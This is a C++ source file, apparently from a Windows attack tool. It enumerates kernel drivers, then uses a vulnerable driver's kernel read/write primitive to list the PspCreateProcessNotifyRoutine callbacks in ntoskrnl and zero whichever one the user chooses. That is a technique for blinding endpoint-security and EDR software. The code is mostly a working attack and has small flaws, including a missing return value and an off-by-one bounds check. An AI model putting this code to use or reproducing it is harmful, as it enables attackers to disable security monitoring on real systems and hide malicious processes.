#include "callbacks.h"



//inits drievers duhh
std::vector<DriverInfo> initdriverinfo() {
	auto NtQuerySysInfo = (pNtQuerySystemInformation)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");

	std::vector<DriverInfo> driverlist;
	ULONG size = 0;
	
	NtQuerySysInfo((SYSTEM_INFORMATION_CLASS)11, nullptr, 0, &size); //size grabbing

	std::vector<BYTE> buffer(size);
	PSYSTEM_MODULE_INFORMATION modules = reinterpret_cast<PSYSTEM_MODULE_INFORMATION>(buffer.data()); // idek


	NTSTATUS status = NtQuerySysInfo(SystemModuleInformation, modules, size, &size);


	if (status == 0) {
		ULONG i = 0;
		while (i < modules->ModulesCount) {
			DriverInfo driver = { 0 };
			driver.address = (UINT64)modules->Modules[i].ImageBaseAddress;
			driver.size = (UINT64)modules->Modules[i].ImageSize;

			//name finding
			const char* namedrv = (const char*)(modules->Modules[i].Name + modules->Modules[i].NameOffset);
			strcpy_s(driver.name, namedrv);
			//printf("drver address: %llx, size: %llx, name: %s\n", driver.address, driver.size, driver.name);  //teting line
			driverlist.push_back(driver);
			i++;
		}
	}
	
	return driverlist;
}

//enum drivers duhh
void findtarget(VulnerableDriver& driver, UINT64 callbacklist, const kerneloffsets& offsets, const std::vector<DriverInfo>& driverlist) {
	UINT64 printer;
	int amount = -1;
	int choice;
	UINT64 array[64];

	printf(" -- pick which address you would like to remove!-- \n");
	for (int i = 0; i < 64; i++) {
		driver.Read(&printer, callbacklist, 0x8);
		if (printer) { 
			//parsing the list
			UINT64 realaddr = printer & ~0xFULL; //clear bottom bit
			driver.Read(&printer, realaddr+0x8, 0x8); //move away from ref.
			//logic for finding out what driver we are inside of
			
			for (int j = 0; j < driverlist.size(); j++) {
				if (printer >= driverlist[j].address && printer <= (driverlist[j].size + driverlist[j].address)) {
					printf("#%d: Callback of %llx in %s\n", i, printer, driverlist[j].name);
					
				}
			}
		}
		array[i] = callbacklist;
		callbacklist += 0x8;
		
	}

	printf("Select callback to delete. Pick a number > 65 for other.  \n");
	scanf_s("%d", &choice);
	if (choice > 64) {
		printf("selected choice not here.\n");
		return;
	}
	printf("Deleting %llx\n", array[choice]);
	UINT64 zero = 0;
	driver.Write(array[choice], zero);
}

UINT64 removecallback(VulnerableDriver& driver, const kerneloffsets& offsets) {
	std::vector<DriverInfo> driverlist = initdriverinfo();
	//find offset at ntoskrnl to find the list
	printf("Listing all callbacks for CreateProcessNotify: \n");
	UINT64 notifylist = offsets.NTOSKRNLbase + offsets.PspCreateProcessNotifyRoutine;
	findtarget(driver, notifylist, offsets, driverlist);
}




